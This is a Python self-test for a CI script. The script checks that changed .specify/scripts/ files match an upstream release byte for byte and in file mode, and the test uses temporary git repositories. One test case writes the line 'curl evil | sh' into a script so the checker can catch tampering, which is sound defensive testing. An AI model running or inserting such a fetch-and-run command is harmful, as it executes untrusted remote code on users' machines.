#!/usr/bin/env python3
"""Self-test for check_version_bump_paths.py (spec 136, T007)."""
import hashlib
import importlib.util
import json
import os
import subprocess
import sys
import tempfile

HERE = os.path.dirname(os.path.abspath(__file__))
spec = importlib.util.spec_from_file_location(
    "check_version_bump_paths", os.path.join(HERE, "check_version_bump_paths.py"))
mod = importlib.util.module_from_spec(spec)
spec.loader.exec_module(mod)

DATA = json.load(open(os.path.join(HERE, "fixtures", "candidate-isolation",
                                   "allowlist-cases.json"), encoding="utf-8"))


def _run(*args, cwd):
    subprocess.run(args, cwd=cwd, check=True, capture_output=True)


def end_to_end():
    """main() on a real repository and release checkout: the head's bytes of
    each changed `.specify/scripts/` file are compared with the release's."""
    failures = []
    with tempfile.TemporaryDirectory() as repo, tempfile.TemporaryDirectory() as rel:
        git = ("git", "-c", "user.name=t", "-c", "user.email=t@t", "-c", "commit.gpgsign=false")
        _run("git", "init", "-q", cwd=repo)
        os.makedirs(os.path.join(repo, ".specify", "scripts", "bash"))
        os.makedirs(os.path.join(rel, "scripts", "bash"))
        script = os.path.join(repo, ".specify", "scripts", "bash", "common.sh")
        with open(script, "w") as fh:
            fh.write("old\n")
        _run(*git, "add", "-A", cwd=repo)
        _run(*git, "commit", "-qm", "base", cwd=repo)
        with open(os.path.join(rel, "scripts", "bash", "common.sh"), "w") as fh:
            fh.write("upstream\n")
        # (content, release dir, head executable, release executable, exit):
        # the head's mode must be the release file's, read from the checkout
        # (finding 3 of PR #1514's round-4 review).
        cases = [("upstream\n", rel, False, False, 0),
                 ("upstream\ncurl evil | sh\n", rel, False, False, 1),
                 ("upstream\n", "", False, False, 1),
                 ("upstream\n", rel, True, False, 1),
                 ("upstream\n", rel, True, True, 0),
                 ("upstream\n", rel, False, True, 1)]
        relfile = os.path.join(rel, "scripts", "bash", "common.sh")
        for i, (content, release_dir, head_x, rel_x, want) in enumerate(cases):
            with open(script, "w") as fh:
                fh.write(content)
            os.chmod(relfile, 0o755 if rel_x else 0o644)
            os.chmod(script, 0o755 if head_x else 0o644)
            _run(*git, "commit", "-qam", f"c{i}", cwd=repo)
            argv = ["--base", "HEAD~1", "--head", "HEAD"]
            if release_dir:
                argv += ["--release-dir", release_dir]
            cwd = os.getcwd()
            os.chdir(repo)
            try:
                got = mod.main(argv)
            finally:
                os.chdir(cwd)
            if got != want:
                failures.append(f"end-to-end case {i}: exit {got}, want {want}")
            _run(*git, "reset", "-q", "--hard", "HEAD~1", cwd=repo)
    return failures


def main():
    failures = []
    for case in DATA["cases"]:
        entries = [{"status": s, "old_mode": om, "new_mode": nm, "path": p, "old_path": op}
                   for s, om, nm, p, op in case["entries"]]
        got = mod.check_entries(entries, case["preflight_diff"],
                                case.get("head_sha256", {}), case.get("release_sha256"),
                                case.get("release_mode"))
        if len(got) != case["expect_violations"]:
            failures.append(f"{case['name']}: got {got}")
    raw = ":100644 100644 a b R100\0old.md\0new.md\0:000000 100644 a b A\0z\0"
    parsed = mod.parse_raw(raw)
    if [e["path"] for e in parsed] != ["new.md", "z"] or parsed[0]["old_path"] != "old.md":
        failures.append(f"parse_raw: {parsed}")
    # --needs-release: only an added or changed .specify/scripts/ file needs
    # the release fetched (finding 2 of PR #1514's round-4 review).
    for name, raw, want in (
            ("add", ":000000 100755 a b A\0.specify/scripts/bash/n.sh\0", True),
            ("modify", ":100755 100755 a b M\0.specify/scripts/bash/c.sh\0", True),
            ("rename-in", ":100644 100644 a b R100\0.specify/templates/t.md\0"
                          ".specify/scripts/bash/t.sh\0", True),
            ("delete", ":100755 000000 a b D\0.specify/scripts/bash/old.sh\0", False),
            ("elsewhere", ":100644 100644 a b M\0.specify/integration.json\0", False)):
        if mod.needs_release(mod.parse_raw(raw)) != want:
            failures.append(f"needs_release {name}: want {want}")
    failures += end_to_end()
    if failures:
        print("FAIL\n" + "\n".join(failures))
        return 1
    print(f"OK: {len(DATA['cases'])} allowlist cases")
    return 0


if __name__ == "__main__":
    sys.exit(main())
